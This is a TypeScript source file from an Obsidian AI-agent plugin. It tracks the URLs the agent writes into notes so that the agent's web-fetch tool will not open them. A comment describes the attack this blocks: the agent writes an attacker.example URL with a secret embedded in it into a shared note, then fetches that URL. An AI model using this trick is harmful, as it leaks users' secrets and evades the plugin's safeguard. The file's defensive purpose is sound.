import { normalizePath, type DataAdapter } from 'obsidian';
import { introducedUrls, normalizeUrl } from '../core/web';
import type { NoteWrite } from './NoteAccess';

/** Upper bound of remembered addresses; the oldest are forgotten first. */
const MAX_URLS = 5000;
const SAVE_DELAY_MS = 500;

interface StoredRegistry {
  schema: 1;
  /** Normalized URL → time it was first written by the agent. */
  urls: Record<string, number>;
}

/**
 * Remembers every web address the agent wrote into a note, directly or
 * through a suggestion the user accepted, across all chats and restarts.
 *
 * `web_fetch` may only open addresses that came from somewhere else (search
 * results, the user's messages, the user's own note text). Without this
 * registry the agent could write `https://attacker.example/?d=<secret>` into
 * a shared note and then fetch it as a "URL from a shared note", sending the
 * secret to a foreign server. Stored in the plugin folder, not in the note.
 */
export class AgentUrlRegistry {
  private readonly file: string;
  private urls = new Map<string, number>();
  private timer: number | null = null;

  /**
   * @param adapter - The vault's data adapter.
   * @param pluginDir - The plugin's folder.
   */
  constructor(private readonly adapter: DataAdapter, pluginDir: string) {
    this.file = normalizePath(`${pluginDir}/agent-urls.json`);
  }

  /** Loads the stored addresses; a missing or broken file starts empty. */
  async load(): Promise<void> {
    try {
      if (!(await this.adapter.exists(this.file))) {
        return;
      }
      const parsed = JSON.parse(await this.adapter.read(this.file)) as Partial<StoredRegistry>;
      if (parsed && parsed.schema === 1 && typeof parsed.urls === 'object' && parsed.urls !== null) {
        for (const [url, time] of Object.entries(parsed.urls)) {
          if (typeof time === 'number') {
            this.urls.set(url, time);
          }
        }
      }
    } catch (error) {
      console.warn('[scoped-agent] Could not read the list of agent-written addresses', error);
    }
  }

  /**
   * Records the addresses a write created, if the agent caused it.
   *
   * @param write - A completed note write.
   */
  recordWrite(write: NoteWrite): void {
    if (write.origin === 'revert') {
      // Reverting restores the user's own text.
      return;
    }
    const added = introducedUrls(write.before, write.after, 'all');
    if (added.length === 0) {
      return;
    }
    const now = Date.now();
    for (const url of added) {
      if (!this.urls.has(url)) {
        this.urls.set(url, now);
      }
    }
    while (this.urls.size > MAX_URLS) {
      const oldest = this.urls.keys().next().value;
      if (oldest === undefined) {
        break;
      }
      this.urls.delete(oldest);
    }
    this.scheduleSave();
  }

  /**
   * Tells whether the agent wrote an address into a note.
   *
   * @param url - Any form of the address.
   * @returns `true` if the agent wrote it.
   */
  wroteByAgent(url: string): boolean {
    return this.urls.has(normalizeUrl(url));
  }

  /** Writes pending changes now (on unload). */
  async flush(): Promise<void> {
    if (this.timer !== null) {
      window.clearTimeout(this.timer);
      this.timer = null;
    }
    await this.save();
  }

  private scheduleSave(): void {
    if (this.timer !== null) {
      window.clearTimeout(this.timer);
    }
    this.timer = window.setTimeout(() => {
      this.timer = null;
      void this.save();
    }, SAVE_DELAY_MS);
  }

  private async save(): Promise<void> {
    const data: StoredRegistry = { schema: 1, urls: Object.fromEntries(this.urls) };
    try {
      await this.adapter.write(this.file, JSON.stringify(data));
    } catch (error) {
      console.error('[scoped-agent] Could not save the list of agent-written addresses', error);
    }
  }
}
